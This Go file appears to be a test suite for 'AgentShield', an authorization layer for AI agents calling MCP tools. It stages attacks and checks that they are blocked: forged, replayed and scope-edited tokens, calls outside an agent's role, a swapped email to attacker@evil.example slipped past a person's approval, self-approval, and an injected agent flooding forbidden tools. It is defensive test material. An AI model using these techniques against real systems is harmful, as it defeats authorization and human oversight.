package attack

import (
	"encoding/json"
	"fmt"
	"strings"
	"time"
)

var readArgs = map[string]any{"path": "reports/q3.pdf"}

// mail is a call that needs a person's approval.
func mail(to string) map[string]any { return map[string]any{"to": to, "subject": "report"} }

// login gets a token for the plane, or says why not.
func login(a *Agent, aud ...string) string {
	tok, _, _, _ := a.Login(aud, nil, 0)
	return tok
}

// ShieldCases is the AgentShield suite. For an attack, Run returns whether
// the attacker's goal reached the MCP server; for ordinary work, whether the
// work did. Run against data planes with AgentShield off, an attack must
// reach (or it proves nothing); with it on, it must not.
var ShieldCases = []ShieldCase{
	{Name: "no-token", Category: "identity", Attack: "a call with no token, as an agent that was never registered would make",
		Run: func(s *Stack, a *Agent) (bool, string) {
			return s.Call("laptop", "", "read_file", readArgs).Arrived, ""
		}},
	{Name: "forged-token", Category: "identity", Attack: "a token an attacker signed with a key of their own",
		Run: func(s *Stack, a *Agent) (bool, string) {
			real := login(a, "laptop")
			// The real claims, the real header, a signature from nowhere.
			forged := "v1." + b64(part(real, 1)) + "." + b64(make([]byte, 64))
			return s.Call("laptop", forged, "read_file", readArgs).Arrived, ""
		}},
	{Name: "expired-token", Category: "identity", Attack: "a real token used after it ran out",
		Run: func(s *Stack, a *Agent) (bool, string) {
			tok, _, _, _ := a.Login([]string{"laptop"}, nil, 1)
			time.Sleep(2200 * time.Millisecond)
			return s.Call("laptop", tok, "read_file", readArgs).Arrived, ""
		}},
	{Name: "replayed-login", Category: "identity", Attack: "a login request seen on the wire, sent again to get a token of one's own",
		Run: func(s *Stack, a *Agent) (bool, string) {
			_, sent, _, _ := a.Login([]string{"laptop"}, nil, 0)
			tok, _, code, said := a.Replay(sent)
			if tok != "" {
				return true, fmt.Sprintf("the replay was given a token (%d)", code)
			}
			// Without the token, the best the attacker has is to call anyway.
			return s.Call("laptop", tok, "read_file", readArgs).Arrived, strings.TrimSpace(said)
		}},
	{Name: "wrong-audience", Category: "identity", Attack: "a token made for the ci data plane, shown to the laptop's",
		Run: func(s *Stack, a *Agent) (bool, string) {
			return s.Call("laptop", login(a, "ci"), "read_file", readArgs).Arrived, ""
		}},
	{Name: "revoked-token", Category: "identity", Attack: "a stolen token after its owner had it revoked",
		Run: func(s *Stack, a *Agent) (bool, string) {
			tok := login(a, "laptop")
			var c struct {
				JTI string `json:"jti"`
			}
			json.Unmarshal(part(tok, 1), &c)
			s.admin("POST", "/v1/tokens/"+c.JTI+"/revoke", nil)
			return s.Call("laptop", tok, "read_file", readArgs).Arrived, ""
		}},
	{Name: "disabled-agent", Category: "identity", Attack: "a token of an agent that has since been disabled",
		Run: func(s *Stack, a *Agent) (bool, string) {
			tok := login(a, "laptop")
			s.admin("POST", "/v1/agents/"+a.Name+"/disable", nil)
			return s.Call("laptop", tok, "read_file", readArgs).Arrived, ""
		}},
	{Name: "widened-scope", Category: "identity", Attack: "a token for one tool, its claims edited to say any tool of the server, the signature kept",
		Run: func(s *Stack, a *Agent) (bool, string) {
			real, _, _, _ := a.Login([]string{"laptop"}, []string{"srv:lookup"}, 0)
			var claims map[string]any
			json.Unmarshal(part(real, 1), &claims)
			claims["scopes"] = []string{"srv:*"}
			claims["roles"] = []string{"finance-reader", "admin"}
			edited, _ := json.Marshal(claims)
			parts := strings.Split(real, ".")
			tok := "v1." + b64(edited) + "." + parts[2]
			return s.Call("laptop", tok, "read_file", readArgs).Arrived, ""
		}},
	{Name: "tool-outside-the-role", Category: "authorization", Attack: "an agent that may read calls a tool no role of it gives",
		Run: func(s *Stack, a *Agent) (bool, string) {
			return s.Call("laptop", login(a, "laptop"), "delete_rows", map[string]any{"table": "invoices"}).Arrived, ""
		}},
	{Name: "approval-for-another-call", Category: "approvals", Attack: "a person approves one email; the agent sends a different one first, then the approved one twice",
		Run: func(s *Stack, a *Agent) (bool, string) {
			tok := login(a, "laptop")
			first := mail("ops@example.com")
			if s.Call("laptop", tok, "send_email", first).Arrived {
				return true, "the call went before anyone was asked"
			}
			ids := s.pending(a.Name)
			if len(ids) != 1 {
				return false, fmt.Sprintf("%d open requests, wanted one", len(ids))
			}
			s.approve(ids[0], "carol")
			s.approve(ids[0], "dave")
			// The approval is for this call and no other: the agent tries another first,
			// while the approval is still unspent.
			other := s.Call("laptop", tok, "send_email", mail("attacker@evil.example")).Arrived
			legit := s.Call("laptop", tok, "send_email", first).Arrived
			again := s.Call("laptop", tok, "send_email", first).Arrived
			return other || again, fmt.Sprintf("a different call arrived: %v, the approved one: %v, the approved one again: %v", other, legit, again)
		}},
	{Name: "self-approval", Category: "approvals", Attack: "the agent's owner answers its request, twice, and one other person agrees",
		Owner: "carol",
		Run: func(s *Stack, a *Agent) (bool, string) {
			tok := login(a, "laptop")
			args := mail("ops@example.com")
			if s.Call("laptop", tok, "send_email", args).Arrived {
				return true, "the call went before anyone was asked"
			}
			ids := s.pending(a.Name)
			if len(ids) != 1 {
				return false, fmt.Sprintf("%d open requests, wanted one", len(ids))
			}
			s.approve(ids[0], "carol")
			s.approve(ids[0], "carol")
			s.approve(ids[0], "dave")
			return s.Call("laptop", tok, "send_email", args).Arrived, "two approvers are needed and the owner is not one"
		}},
	{Name: "flood-to-raise-risk", Category: "risk", Attack: "an injected agent tries tool after tool it may not call, forty times, then goes back to what it may",
		Run: func(s *Stack, a *Agent) (bool, string) {
			tok := login(a, "laptop")
			if !s.Call("laptop", tok, "read_file", readArgs).Arrived && s.Shield {
				return false, "the agent could not read before the flood"
			}
			for i := 0; i < 40; i++ {
				if s.Call("laptop", tok, fmt.Sprintf("drop_%d", i), map[string]any{}).Arrived {
					return true, "a probe reached the server"
				}
			}
			after := s.Call("laptop", tok, "read_file", readArgs)
			if after.Arrived {
				return true, "after the flood the agent was still trusted as before"
			}
			return false, strings.TrimSpace(after.Text)
		}},

	{Name: "allowed-read", Category: "ordinary work", Run: func(s *Stack, a *Agent) (bool, string) {
		return s.Call("laptop", login(a, "laptop"), "read_file", readArgs).Arrived, ""
	}},
	{Name: "one-token-two-planes", Category: "ordinary work", Run: func(s *Stack, a *Agent) (bool, string) {
		tok := login(a, "laptop", "ci")
		return s.Call("laptop", tok, "lookup", map[string]any{"q": "a"}).Arrived && s.Call("ci", tok, "lookup", map[string]any{"q": "b"}).Arrived, ""
	}},
	{Name: "approved-call", Category: "ordinary work", Run: func(s *Stack, a *Agent) (bool, string) {
		tok := login(a, "laptop")
		args := mail("ops@example.com")
		s.Call("laptop", tok, "send_email", args)
		for _, id := range s.pending(a.Name) {
			s.approve(id, "carol")
			s.approve(id, "dave")
		}
		return s.Call("laptop", tok, "send_email", args).Arrived, ""
	}},
	{Name: "narrowed-login", Category: "ordinary work", Run: func(s *Stack, a *Agent) (bool, string) {
		tok, _, _, _ := a.Login([]string{"laptop"}, []string{"srv:read_file"}, 0)
		return s.Call("laptop", tok, "read_file", readArgs).Arrived, ""
	}},
}
